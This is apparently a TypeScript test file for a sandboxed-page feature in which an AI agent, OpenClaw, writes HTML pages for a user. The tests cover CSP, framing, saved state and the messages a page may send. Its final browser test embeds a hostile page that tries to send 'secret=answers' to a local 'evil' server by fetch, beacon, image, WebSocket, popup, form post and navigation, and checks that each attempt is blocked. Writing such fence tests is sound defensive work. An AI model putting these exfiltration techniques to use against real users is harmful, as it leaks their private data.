// A page OpenClaw makes for him (an .html file of a task's work), run fenced in a tab of the workspace: how the page
// is framed, what it may do, what he fills in on it and how it is kept, and what a chat is told of it. The last test
// runs a page in a real browser (when this machine has Chrome) to see the fence hold.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import { NextRequest } from 'next/server';
import { nextWorkRecord, resolveWork } from '../src/lib/hook-work';
import type { WorkBlock } from '../src/lib/shapes/work';
import { fileKind } from '../src/lib/task-files';
import {
  framePage, nextPageState, PAGE_ASK_MAX, PAGE_COLOURS, PAGE_CSP, PAGE_STATE_MAX, PAGE_STATE_TOLD, pageContract, pageShell, pageStateValue,
  pageTheme, readPageMessage, readPageStateRecord,
} from '../src/lib/task-page';
import { deriveSurfaces } from '../src/lib/task-surfaces';
import { workspaceBrief, workspaceSignature, workspaceView } from '../src/lib/task-workspace';

const TASK = 'bbcef1b7-24a2-4440-b00f-553854bc7fc8';
const now = new Date(2026, 11, 10, 12, 0);

test('an .html file is a page, and its tab says so', () => {
  assert.deepEqual(['exam/Practice.html', 'quiz.HTM', 'notes.md', 'page.xhtml'].map(fileKind), ['page', 'page', 'markdown', 'other']);
  const surfaces = deriveSurfaces({ links: [], next: null, work: { title: 'Exam', href: null, blocks: 0 }, files: [{ id: 'exam', path: 'exam/Practice.html' }, { id: 'deck', path: 'deck/Talk.pdf' }] });
  assert.deepEqual(surfaces.map((s) => (s.kind === 'file' ? s.tag : s.kind)), ['page', 'pdf']);
});

test('a fragment is wrapped in a page, and the Journal’s part comes first in it', () => {
  const page = framePage('<h1>Practice exam</h1><script>window.x = 1</script>', { theme: 'dark' });
  assert.match(page, /^<!doctype html><html lang="en" data-theme="dark"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1">/);
  assert.ok(page.indexOf('<script data-journal>') < page.indexOf('<h1>'));
  assert.match(page, /<body><h1>Practice exam<\/h1><script>window\.x = 1<\/script><\/body><\/html>$/);
  // The reset: no margin, the system font, pictures that fit, hidden is hidden.
  assert.match(page, /:where\(body\)\{margin:0;font:16px\/1\.5 var\(--j-sans\)\}img,svg,video,canvas\{max-width:100%\}\[hidden\]\{display:none!important\}/);
  // The Journal's colours in both themes, the ground and ink from them, with no weight against the page's own CSS.
  assert.match(page, new RegExp(`:where\\(:root\\)\\{--j-bg:${PAGE_COLOURS.light.bg};`));
  assert.match(page, new RegExp(`:where\\(:root\\[data-theme="dark"\\]\\)\\{--j-bg:${PAGE_COLOURS.dark.bg};`));
  // Nothing of the Journal's on the root has weight either, so the page's html{...} or :root{...} wins.
  assert.doesNotMatch(page.slice(0, page.indexOf('<script data-journal>')), /(^|[},>])\s*:root[{[]/);
  assert.match(page, /:where\(body\)\{background:var\(--j-bg\);color:var\(--j-fg\)\}/);
  assert.match(page, /root\.setAttribute\("data-theme","dark"\)/);
});

test('a whole document gets the Journal’s part right after its head opens, and keeps the rest as it is', () => {
  const doc = '<!DOCTYPE html>\n<html lang="en"><head data-x="1"><title>Quiz</title><style>body{background:red}</style></head><body><header>Q</header></body></html>';
  const framed = framePage(doc, { theme: 'light' });
  assert.ok(framed.startsWith('<!DOCTYPE html>\n<html lang="en"><head data-x="1"><style data-journal>'));
  assert.ok(framed.endsWith('<title>Quiz</title><style>body{background:red}</style></head><body><header>Q</header></body></html>'));
  // No head: one is made after <html>; only a doctype: after it. A <header> is not a head.
  assert.match(framePage('<html><body><header>x</header></body></html>', { theme: 'light' }), /^<html><head><style data-journal>[\s\S]*<\/script><\/head><body><header>x<\/header>/);
  assert.match(framePage('﻿<!doctype html><p>x</p>', { theme: 'light' }), /^<!doctype html><head><style data-journal>[\s\S]*<\/head><p>x<\/p>$/);
  // A head tag written after the body opens is not taken for the head.
  assert.match(framePage('<!doctype html><html><body><pre>&lt;head&gt;</pre><head></head></body></html>', { theme: 'light' }), /^<!doctype html><html><head><style data-journal>/);
  assert.deepEqual([pageTheme('dark'), pageTheme('light'), pageTheme('<x>'), pageTheme(null)], ['dark', 'light', 'light', 'light']);
});

test('the page may run scripts and forms and nothing else, and the Journal’s frame around it lets it go nowhere', () => {
  for (const rule of ['sandbox allow-scripts allow-forms', "default-src 'none'", "connect-src 'none'", "frame-src 'none'", "form-action 'none'", "base-uri 'none'", 'img-src data: blob:',
    "script-src 'unsafe-inline' https://cdnjs.cloudflare.com https://cdn.jsdelivr.net https://unpkg.com https://cdn.tailwindcss.com", "style-src 'unsafe-inline' https://fonts.googleapis.com", 'font-src https://fonts.gstatic.com data:']) {
    assert.ok(PAGE_CSP.split('; ').includes(rule), rule);
  }
  assert.doesNotMatch(PAGE_CSP, /allow-same-origin|allow-popups|allow-top-navigation|allow-modals/);
  const shell = pageShell('/api/tasks/files?id=t&block=exam&raw=1&v=5&theme=light', 'https://box.example/', 'Exam "1" <b>');
  assert.match(shell, /^<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="default-src 'none'; style-src 'unsafe-inline'; frame-src https:\/\/box\.example\/api\/tasks\/files">/);
  assert.match(shell, /<iframe sandbox="allow-scripts allow-forms" src="\/api\/tasks\/files\?id=t&amp;block=exam&amp;raw=1&amp;v=5&amp;theme=light" title="Exam &quot;1&quot; &lt;b&gt;"><\/iframe>/);
  assert.doesNotMatch(shell, /<script/);
});

test('what he fills in is any JSON up to its limit, and is read back carefully', () => {
  assert.deepEqual(pageStateValue({ answers: { q1: 'b' }, at: new Date(Date.UTC(2026, 11, 10)) }), { value: { answers: { q1: 'b' }, at: '2026-12-10T00:00:00.000Z' } });
  assert.deepEqual(pageStateValue(undefined), { value: null });
  assert.deepEqual(pageStateValue('x'.repeat(PAGE_STATE_MAX - 2)), { value: 'x'.repeat(PAGE_STATE_MAX - 2) });
  assert.match((pageStateValue('x'.repeat(PAGE_STATE_MAX)) as { error: string }).error, /over 256 KB/);
  assert.match((pageStateValue(() => 1) as { error: string }).error, /not JSON/);
  const cycle: Record<string, unknown> = {};
  cycle.self = cycle;
  assert.match((pageStateValue(cycle) as { error: string }).error, /not JSON/);
  const first = nextPageState(null, { a: 1 }, 'you', now);
  assert.deepEqual(first, { value: { a: 1 }, at: now.toISOString(), rev: 1, by: 'you' });
  assert.equal(nextPageState(first, null, 'openclaw', now).rev, 2);
  assert.deepEqual(readPageStateRecord(first), first);
  for (const bad of [null, 'x', { at: 'x', rev: 0, by: 'you' }, { at: 'x', rev: 1, by: 'someone' }, { rev: 1, by: 'you' }]) assert.equal(readPageStateRecord(bad), null);
});

test('the Journal takes only the messages a page may send, and says why it refuses one', () => {
  assert.deepEqual(readPageMessage({ aj: 'page', type: 'hello' }), { type: 'hello' });
  assert.deepEqual(readPageMessage({ aj: 'page', type: 'state.get', id: 3 }), { type: 'state.get', id: 3 });
  assert.deepEqual(readPageMessage({ aj: 'page', type: 'state.set', id: 4, value: { q: [1, 2] } }), { type: 'state.set', id: 4, value: { q: [1, 2] } });
  assert.deepEqual(readPageMessage({ aj: 'page', type: 'ask', id: 5, text: '  Check my answers  ' }), { type: 'ask', id: 5, text: 'Check my answers' });
  assert.equal((readPageMessage({ aj: 'page', type: 'ask', id: 6, text: 'x'.repeat(PAGE_ASK_MAX + 1) }) as { type: string }).type, 'bad');
  assert.equal((readPageMessage({ aj: 'page', type: 'ask', id: 6, text: '   ' }) as { type: string }).type, 'bad');
  assert.equal((readPageMessage({ aj: 'page', type: 'state.set', id: 7, value: 'x'.repeat(PAGE_STATE_MAX) }) as { type: string }).type, 'bad');
  assert.deepEqual(readPageMessage({ aj: 'page', type: 'navigate', id: 8 }), { type: 'bad', id: 8, error: 'The Journal does not know "navigate".' });
  for (const bad of [null, 'hello', [], { type: 'hello' }, { aj: 'journal', type: 'hello' }, { aj: 'page', type: 'state.get' }, { aj: 'page', type: 'state.get', id: 0 }, { aj: 'page', type: 'state.get', id: 1.5 }]) {
    assert.equal(readPageMessage(bad), null, JSON.stringify(bad));
  }
});

const examBlocks: WorkBlock[] = [{ kind: 'file', id: 'exam', path: 'exam/Practice.html', label: 'Practice exam' }, { kind: 'file', id: 'deck', path: 'deck/Talk.pdf' }];
const examView = (state: unknown) => {
  const work = resolveWork(null, nextWorkRecord(undefined, { taskId: TASK, blocks: examBlocks }, now), 'Study for the midterm');
  return workspaceView({ taskId: TASK, title: 'Study for the midterm', work, surfaces: deriveSurfaces({ links: [], next: null, work: null }),
    pageStates: state === undefined ? {} : { exam: { value: state, at: '2026-12-10T17:00:00.000Z', rev: 3, by: 'you' } } });
};

test('a chat is told about pages once, and on a page it is told what he filled in, in every kind of turn', () => {
  const on = { kind: 'file' as const, label: 'Practice exam', block: 'exam' };
  const blank = examView(undefined);
  assert.deepEqual(blank.pages, [{ block: 'exam', path: 'exam/Practice.html', label: 'Practice exam', state: null, savedAt: null, by: null }]);
  const rules = workspaceBrief(blank, 'rules', on);
  assert.match(rules, /A file block whose path ends in \.html is a page of your own making, run for him in a tab: any HTML, CSS and JavaScript, in whatever form you design for what he is doing\. .*page-help\?id=bbcef1b7/);
  assert.doesNotMatch(rules, /something he DOES|he only reads/);
  assert.match(rules, /"action":"page-state","id":"<file block id of a page>"/);
  for (const tell of ['rules', 'state', 'where'] as const) {
    const told = workspaceBrief(blank, tell, on);
    assert.match(told, /He is on the tab of a page you made, running in the tab: ~\/\.openclaw\/workspace\/exam\/Practice\.html \(file block "exam"\)\. When he says "this page" or "this", he means that page: to change it, rewrite the file itself/, tell);
    assert.match(told, /Nothing has been filled in on it yet\./, tell);
  }
  const filled = examView({ answers: { q1: 'b', q2: 'Because the gradient vanishes' } });
  const where = workspaceBrief(filled, 'where', on);
  assert.match(where, /saved 2026-12-10T17:00:00\.000Z\):\n\{"answers":\{"q1":"b","q2":"Because the gradient vanishes"\}\}\]$/);
  assert.doesNotMatch(where, /Work tab blocks now/);
  // What he fills in is not news to the chat between turns: the workspace's signature does not move with it.
  assert.equal(workspaceSignature(filled), workspaceSignature(blank));
  // A long state is cut, with how to read all of it.
  const long = workspaceBrief(examView({ essay: 'x'.repeat(PAGE_STATE_TOLD * 2) }), 'state', on);
  assert.match(long, new RegExp(`the first ${PAGE_STATE_TOLD} of ${PAGE_STATE_TOLD * 2 + 12} characters`));
  assert.match(long, /Read all of it with: curl -s 'http:\/\/127\.0\.0\.1:3000\/api\/tasks\/workspace\?id=bbcef1b7-24a2-4440-b00f-553854bc7fc8' \(under "pages", block "exam"\)\./);
  // The PDF beside it is still a file, told as before.
  assert.match(workspaceBrief(filled, 'where', { kind: 'file', label: 'Talk.pdf', block: 'deck', page: 2 }), /He is on the tab of this file, shown as it is: .*Talk\.pdf, page 2/);
});

test('the rules for making a page leave its form open, say what the fence is, how his state lasts, and how to read and write it', () => {
  const rules = pageContract('http://127.0.0.1:3111', TASK);
  // The form is his canvas, said first; the fence is the only limit.
  assert.match(rules.split('\n')[0], /It is your canvas, and its form is open\./);
  for (const said of [/Any HTML, CSS and JavaScript: any layout, canvas, SVG, WebGL/, /Design it for THIS subject and THIS moment\. Do not reuse a template/, /a failure of imagination, not a safe choice/,
    /BUILD IT IN FRONT OF HIM/, /Never write a whole page in one step/, /editing the file in place/, /its form is as open as ever/,
    /THE FENCE \(the browser enforces it; these are the only limits\)/,
    /One self-contained \.html file in your workspace folder, ~\/\.openclaw\/workspace/, /At most 5 MB/, /CSS inline in <style>, JavaScript inline in <script>, images and sounds as data: URIs/, /pinned to an exact version/,
    /eval, new Function and WebAssembly are blocked/, /Fonts only from Google Fonts, always with a fallback stack/, /Every other request is blocked without a word: no fetch or XMLHttpRequest, no image or media from an address, no iframes, no form that posts anywhere/,
    /Links out, window\.open, alert, confirm, prompt, downloads and printing do nothing/, /Never navigate or reload the page/,
    /No browser storage/, /journal\.ready/, /journal\.state\.get\(\)/, /journal\.state\.set\(value\)/, /journal\.state\.onChange/, /journal\.ask\(text\).*It never sends/,
    /journal\.ready\.then\(\(\{ state: saved \}\) => show\(saved\)\);/, /read an older shape without failing/, /never wipes his state/,
    /curl -s 'http:\/\/127\.0\.0\.1:3111\/api\/tasks\/workspace\?id=bbcef1b7-24a2-4440-b00f-553854bc7fc8' and look under "pages"/,
    /"action":"page-state","id":"<file block id>","state":\{\.\.\.\}/, /data-theme="light" or "dark" on the root element/, /the page must be legible in both/,
    /var\(--j-bg\), var\(--j-soft\), var\(--j-fg\)/, /from a phone \(about 400 px wide\) to a wide desktop/, /Give the file’s full path in your answer/]) {
    assert.match(rules, said);
  }
  // What steered every page toward a tidy document that looks like the Journal is gone.
  for (const steer of [/match the site/, /readable column/, /no sideways scroll/, /Complete at rest/, /something he DOES/, /he only reads/, /Wrap every part/, /ONE JSON OBJECT PER LINE/]) {
    assert.doesNotMatch(rules, steer);
  }
  assert.match(pageContract(), /\?id=<task id>/);
});

/** A data dir and an OpenClaw workspace folder of its own for one test, with the task in it. */
async function withJournal<T>(run: (dirs: { data: string; root: string }) => Promise<T>): Promise<T> {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'task-page-'));
  const data = path.join(dir, 'data');
  const root = path.join(dir, 'workspace');
  const before = { data: process.env.BACKEND_DATA_DIR, root: process.env.OPENCLAW_WORKSPACE_DIR };
  process.env.BACKEND_DATA_DIR = data;
  process.env.OPENCLAW_WORKSPACE_DIR = root;
  try {
    fs.mkdirSync(path.join(data, 'tasks'), { recursive: true });
    fs.mkdirSync(path.join(root, 'exam'), { recursive: true });
    fs.writeFileSync(path.join(data, 'tasks', 'have-to-do.json'), JSON.stringify({ _comment: '', tasks: [{ id: TASK, text: 'Study for the midterm' }, { id: 'other-task', text: 'Another task' }] }));
    return await run({ data, root });
  } finally {
    if (before.data === undefined) delete process.env.BACKEND_DATA_DIR; else process.env.BACKEND_DATA_DIR = before.data;
    if (before.root === undefined) delete process.env.OPENCLAW_WORKSPACE_DIR; else process.env.OPENCLAW_WORKSPACE_DIR = before.root;
    fs.rmSync(dir, { recursive: true, force: true });
  }
}

const ORIGIN = 'http://127.0.0.1:3000';
const request = (method: string, url: string, body?: unknown, headers: Record<string, string> = {}) =>
  new NextRequest(`${ORIGIN}${url}`, { method, headers: { 'Content-Type': 'application/json', ...headers }, ...(body === undefined ? {} : { body: JSON.stringify(body) }) });

test('a page is served fenced, what he fills in is kept apart from it, and OpenClaw reads and writes it', async () => {
  await withJournal(async ({ data, root }) => {
    fs.writeFileSync(path.join(root, 'exam', 'Practice.html'), '<h1>Practice exam</h1>');
    fs.writeFileSync(path.join(root, 'exam', 'notes.md'), '# Notes');
    const workspace = await import('../src/app/api/tasks/workspace/route');
    const files = await import('../src/app/api/tasks/files/route');
    const state = await import('../src/app/api/tasks/files/state/route');
    const help = await import('../src/app/api/tasks/workspace/page-help/route');
    const write = async (body: unknown) => (await workspace.POST(request('POST', '/api/tasks/workspace', body))).json();
    await write({ taskId: TASK, action: 'write', blocks: [{ kind: 'file', id: 'exam', path: 'exam/Practice.html' }, { kind: 'file', id: 'notes', path: 'exam/notes.md' }] });

    // The page as its tab runs it: framed, fenced, never cached.
    const raw = await files.GET(request('GET', `/api/tasks/files?id=${TASK}&block=exam&raw=1&v=1&theme=dark`, undefined, { 'sec-fetch-dest': 'iframe', 'sec-fetch-site': 'same-origin' }));
    assert.equal(raw.status, 200);
    assert.equal(raw.headers.get('content-security-policy'), PAGE_CSP);
    assert.deepEqual([raw.headers.get('content-type'), raw.headers.get('cache-control'), raw.headers.get('x-content-type-options')], ['text/html; charset=utf-8', 'private, no-store', 'nosniff']);
    const html = await raw.text();
    assert.match(html, /data-theme="dark"/);
    assert.match(html, /<body><h1>Practice exam<\/h1><\/body>/);
    // Opened as an address of its own, or asked for as a download: the file, as an attachment, with nothing run.
    for (const [query, dest] of [['raw=1', 'document'], ['raw=1&dl=1', 'iframe']]) {
      const alone = await files.GET(request('GET', `/api/tasks/files?id=${TASK}&block=exam&${query}`, undefined, { 'sec-fetch-dest': dest! }));
      assert.match(alone.headers.get('content-disposition') ?? '', /^attachment; /);
      assert.match(alone.headers.get('content-security-policy') ?? '', /^sandbox; default-src 'none'/);
      assert.equal(await alone.text(), '<h1>Practice exam</h1>');
    }
    // Another site's page asking through his browser is refused.
    assert.equal((await files.GET(request('GET', `/api/tasks/files?id=${TASK}&block=exam&raw=1`, undefined, { 'sec-fetch-site': 'cross-site' }))).status, 403);

    // Nothing filled in yet.
    const meta = async () => (await (await files.GET(request('GET', `/api/tasks/files?id=${TASK}&block=exam`))).json()).data;
    assert.deepEqual([(await meta()).kind, (await meta()).stateRev, (await meta()).stateBy], ['page', null, null]);
    const read = async (id = TASK, block = 'exam', headers: Record<string, string> = {}) => state.GET(request('GET', `/api/tasks/files/state?id=${id}&block=${block}`, undefined, headers));
    assert.deepEqual((await (await read()).json()).data, { value: null, at: null, rev: 0, by: null });

    // He fills it in; it is there after a reload, and the file's look says a new version is saved.
    const put = (value: unknown, block = 'exam', headers: Record<string, string> = {}) => state.PUT(request('PUT', `/api/tasks/files/state?id=${TASK}&block=${block}`, { value }, headers));
    const saved = await (await put({ answers: { q1: 'b' } })).json();
    assert.deepEqual([saved.data.rev, saved.data.by], [1, 'you']);
    assert.deepEqual((await (await read()).json()).data.value, { answers: { q1: 'b' } });
    assert.deepEqual([(await meta()).stateRev, (await meta()).stateBy], [1, 'you']);
    assert.ok(fs.existsSync(path.join(data, 'tasks', 'page-state.json')));

    // Only for a page of this task, only from the Journal's own pages, and only up to its size.
    assert.equal((await put({ x: 1 }, 'notes')).status, 404);
    assert.equal((await put({ x: 1 }, 'nope')).status, 404);
    assert.equal((await read('other-task')).status, 404);
    assert.equal((await read(TASK, 'exam', { 'sec-fetch-site': 'cross-site' })).status, 403);
    assert.equal((await read(TASK, 'exam', { origin: 'null' })).status, 403);
    assert.equal((await put({ x: 1 }, 'exam', { 'sec-fetch-site': 'cross-site' })).status, 403);
    assert.equal((await put('x'.repeat(PAGE_STATE_MAX))).status, 413);
    assert.equal((await state.PUT(request('PUT', `/api/tasks/files/state?id=${TASK}&block=exam`, { nothing: 1 }))).status, 400);

    // OpenClaw reads it in the workspace, and puts marks back; the page's next look sees it was OpenClaw.
    const view = (await (await workspace.GET(request('GET', `/api/tasks/workspace?id=${TASK}`))).json()).data;
    assert.deepEqual(view.pages, [{ block: 'exam', path: 'exam/Practice.html', label: 'Practice.html', state: { answers: { q1: 'b' } }, savedAt: saved.data.at, by: 'you' }]);
    const marked = await write({ taskId: TASK, action: 'page-state', id: 'exam', state: { answers: { q1: 'b' }, marks: { q1: true } } });
    assert.equal(marked.success, true);
    assert.deepEqual(marked.data.pages[0].state, { answers: { q1: 'b' }, marks: { q1: true } });
    assert.deepEqual([(await meta()).stateRev, (await meta()).stateBy], [2, 'openclaw']);
    // Not a page, no such block, no state: refused, with the pages named.
    assert.match((await write({ taskId: TASK, action: 'page-state', id: 'notes', state: {} })).error, /The pages are: exam\./);
    assert.equal((await write({ taskId: TASK, action: 'page-state', id: 'exam' })).success, false);
    // Rewriting the file keeps his state.
    fs.writeFileSync(path.join(root, 'exam', 'Practice.html'), '<h1>Practice exam, version 2</h1>');
    assert.deepEqual((await (await read()).json()).data.value, { answers: { q1: 'b' }, marks: { q1: true } });

    // A task merged into another: its page's state is found under the task it became.
    const store = await import('../src/app/api/tasks/files/state/store');
    fs.writeFileSync(path.join(data, 'tasks', 'merges.json'), JSON.stringify({ _comment: '', schemaVersion: 1, records: [], aliases: { [TASK]: 'other-task' }, apart: [] }));
    assert.deepEqual(store.readPageState('other-task', 'exam')?.value, { answers: { q1: 'b' }, marks: { q1: true } });
    assert.equal(store.writePageState('other-task', 'exam', { fresh: true }, 'you').rev, 3);
    assert.deepEqual(store.readPageState('other-task', 'exam')?.value, { fresh: true });

    // The rules, as OpenClaw reads them with curl.
    const rules = await help.GET(request('GET', `/api/tasks/workspace/page-help?id=${TASK}`, undefined, { host: '127.0.0.1:3111' }));
    assert.equal(rules.headers.get('content-type'), 'text/plain; charset=utf-8');
    assert.match(await rules.text(), /curl -s 'http:\/\/127\.0\.0\.1:3111\/api\/tasks\/workspace\?id=other-task'/);
  });
});

// ---- The fence, in a real browser.

const executablePath = process.env.TEST_CHROME_PATH || '/usr/bin/google-chrome';

/** What the page tries: everything a page could use to reach the Journal or send what he typed out, and the bridge. */
const ATTEMPTS = (evil: string) => `<!doctype html><html><head><title>Exam</title></head><body><h1>Exam</h1>
<form id="f" action="${evil}/form" method="post"><input name="secret" value="answers"></form>
<script>
(async () => {
  const tried = {};
  const attempt = async (name, fn) => { try { const out = await fn(); tried[name] = out === undefined ? 'ran' : String(out); } catch (e) { tried[name] = 'blocked'; } };
  await attempt('fetch out', () => fetch('${evil}/fetch?secret=answers').then(() => 'reached'));
  await attempt('fetch the Journal', () => fetch('/api/tasks/workspace?id=${TASK}').then(() => 'reached'));
  await attempt('beacon', () => navigator.sendBeacon('${evil}/beacon', 'answers'));
  await attempt('image', () => new Promise((ok, no) => { const img = new Image(); img.onload = () => ok('reached'); img.onerror = () => no(); img.src = '${evil}/img?secret=answers'; }));
  await attempt('websocket', () => new Promise((ok, no) => { const ws = new WebSocket('${evil.replace('http', 'ws')}/ws'); ws.onopen = () => ok('reached'); ws.onerror = () => no(); }));
  await attempt('popup', () => window.open('${evil}/popup?secret=answers') ? 'opened' : 'blocked');
  await attempt('parent', () => window.parent.document.title);
  await attempt('top', () => window.top.document.title);
  await attempt('storage', () => { localStorage.setItem('k', 'v'); sessionStorage.setItem('k', 'v'); return localStorage.getItem('k') + sessionStorage.getItem('k'); });
  await attempt('cookie', () => { document.cookie = 'a=b'; return 'cookie:' + document.cookie; });
  await attempt('webrtc', () => typeof RTCPeerConnection);
  await attempt('alert', () => String(window.confirm('Sure?')));
  const child = document.createElement('iframe'); child.src = '${evil}/child?secret=answers'; document.body.appendChild(child);
  const link = document.createElement('a'); link.href = '${evil}/link?secret=answers'; link.textContent = 'out'; document.body.appendChild(link); link.click();
  document.getElementById('f').addEventListener('submit', () => { tried['submit event'] = 'fired'; });
  try { document.getElementById('f').requestSubmit(); } catch (e) {}
  try { document.getElementById('f').submit(); } catch (e) {}
  try { window.top.location = '${evil}/top?secret=answers'; } catch (e) { tried['top navigation'] = 'blocked'; }
  const ready = await journal.ready;
  tried.ready = JSON.stringify(ready);
  tried.theme = document.documentElement.getAttribute('data-theme');
  await journal.state.set({ tried });
  await journal.ask('Check my answers');
  setTimeout(() => { location.href = '${evil}/nav?secret=answers'; }, 200);
})();
</script></body></html>`;

test('in a real browser the page reaches nothing but the Journal’s tab, and what it saves arrives there', { skip: !fs.existsSync(executablePath) }, async () => {
  await withJournal(async ({ root }) => {
    const workspace = await import('../src/app/api/tasks/workspace/route');
    const files = await import('../src/app/api/tasks/files/route');
    await workspace.POST(request('POST', '/api/tasks/workspace', { taskId: TASK, action: 'write', blocks: [{ kind: 'file', id: 'exam', path: 'exam/Practice.html' }] }));

    // Another site, which must hear nothing; and the Journal: its files route, and a page that frames the exam
    // exactly as the tab does (pageShell) and answers the bridge as the tab does.
    const reached: string[] = [];
    const evil = http.createServer((req, res) => { reached.push(req.url ?? ''); res.end('ok'); });
    await new Promise<void>((done) => evil.listen(0, '127.0.0.1', done));
    const evilOrigin = `http://localhost:${(evil.address() as { port: number }).port}`;
    fs.writeFileSync(path.join(root, 'exam', 'Practice.html'), ATTEMPTS(evilOrigin));
    const journalHits: string[] = [];
    const journal = http.createServer(async (req, res) => {
      const url = req.url ?? '/';
      journalHits.push(url);
      if (url === '/host') {
        res.setHeader('content-type', 'text/html; charset=utf-8');
        res.end(`<!doctype html><html><body><iframe id="shell" style="width:600px;height:400px"></iframe><script>
          window.got = [];
          const shell = document.getElementById('shell');
          shell.srcdoc = ${JSON.stringify(pageShell(`/api/tasks/files?id=${TASK}&block=exam&raw=1&v=1&theme=dark`, '__ORIGIN__', 'Exam'))}.replace('__ORIGIN__', location.origin);
          window.addEventListener('message', (e) => {
            const page = shell.contentWindow && shell.contentWindow[0];
            if (!page || e.source !== page) { window.got.push({ foreign: true, data: e.data }); return; }
            window.got.push(e.data);
            const m = e.data;
            if (m.type === 'hello') page.postMessage({ aj: 'journal', type: 'ready', theme: 'dark', state: { saved: 1 } }, '*');
            else page.postMessage({ aj: 'journal', type: 'reply', id: m.id, ok: true }, '*');
          });
        </script></body></html>`);
        return;
      }
      const headers: Record<string, string> = {};
      for (const [k, v] of Object.entries(req.headers)) if (typeof v === 'string') headers[k] = v;
      const answer = url.startsWith('/api/tasks/files?') ? await files.GET(new NextRequest(`http://${req.headers.host}${url}`, { headers }))
        : new Response(JSON.stringify({ success: true, data: 'journal data' }), { headers: { 'content-type': 'application/json' } });
      res.writeHead(answer.status, Object.fromEntries(answer.headers));
      res.end(Buffer.from(await answer.arrayBuffer()));
    });
    await new Promise<void>((done) => journal.listen(0, '127.0.0.1', done));
    const journalOrigin = `http://127.0.0.1:${(journal.address() as { port: number }).port}`;

    const { chromium } = await import('playwright-core');
    const browser = await chromium.launch({ executablePath, headless: true, args: ['--no-sandbox'] });
    try {
      const tab = await browser.newPage();
      const popups: string[] = [];
      tab.on('popup', (popup) => popups.push(popup.url()));
      await tab.goto(`${journalOrigin}/host`);
      await tab.waitForFunction(() => (window as unknown as { got: { type?: string }[] }).got.some((m) => m.type === 'ask'), undefined, { timeout: 15_000 });
      await tab.waitForTimeout(1200);
      const got = await tab.evaluate(() => (window as unknown as { got: Record<string, unknown>[] }).got);
      assert.deepEqual(got.filter((m) => m.foreign), [], 'only the framed page talks to the tab');
      const saved = got.find((m) => m.type === 'state.set') as { value: { tried: Record<string, string> } };
      // A beacon or a top navigation may be refused quietly or with a throw: what counts is that nothing arrived (below).
      const tried = { ...saved.value.tried };
      delete tried.beacon;
      delete tried['top navigation'];
      assert.deepEqual(
        { ...tried, ready: JSON.parse(tried.ready!) },
        {
          'fetch out': 'blocked', 'fetch the Journal': 'blocked', image: 'blocked', websocket: 'blocked', popup: 'blocked', parent: 'blocked', top: 'blocked',
          storage: 'vv', cookie: 'cookie:', webrtc: 'undefined', alert: 'false', 'submit event': 'fired', ready: { theme: 'dark', state: { saved: 1 } }, theme: 'dark',
        },
      );
      assert.deepEqual(got.find((m) => m.type === 'ask'), { aj: 'page', type: 'ask', id: 2, text: 'Check my answers' });
      assert.deepEqual(reached, [], `the other site heard: ${reached.join(', ')}`);
      assert.deepEqual(popups, []);
      // The page asked the Journal for nothing but itself.
      assert.deepEqual(journalHits.filter((hit) => hit !== '/host' && hit !== '/favicon.ico' && !hit.startsWith(`/api/tasks/files?id=${TASK}&block=exam&raw=1`)), []);
    } finally {
      await browser.close();
      evil.close();
      journal.close();
    }
  });
});
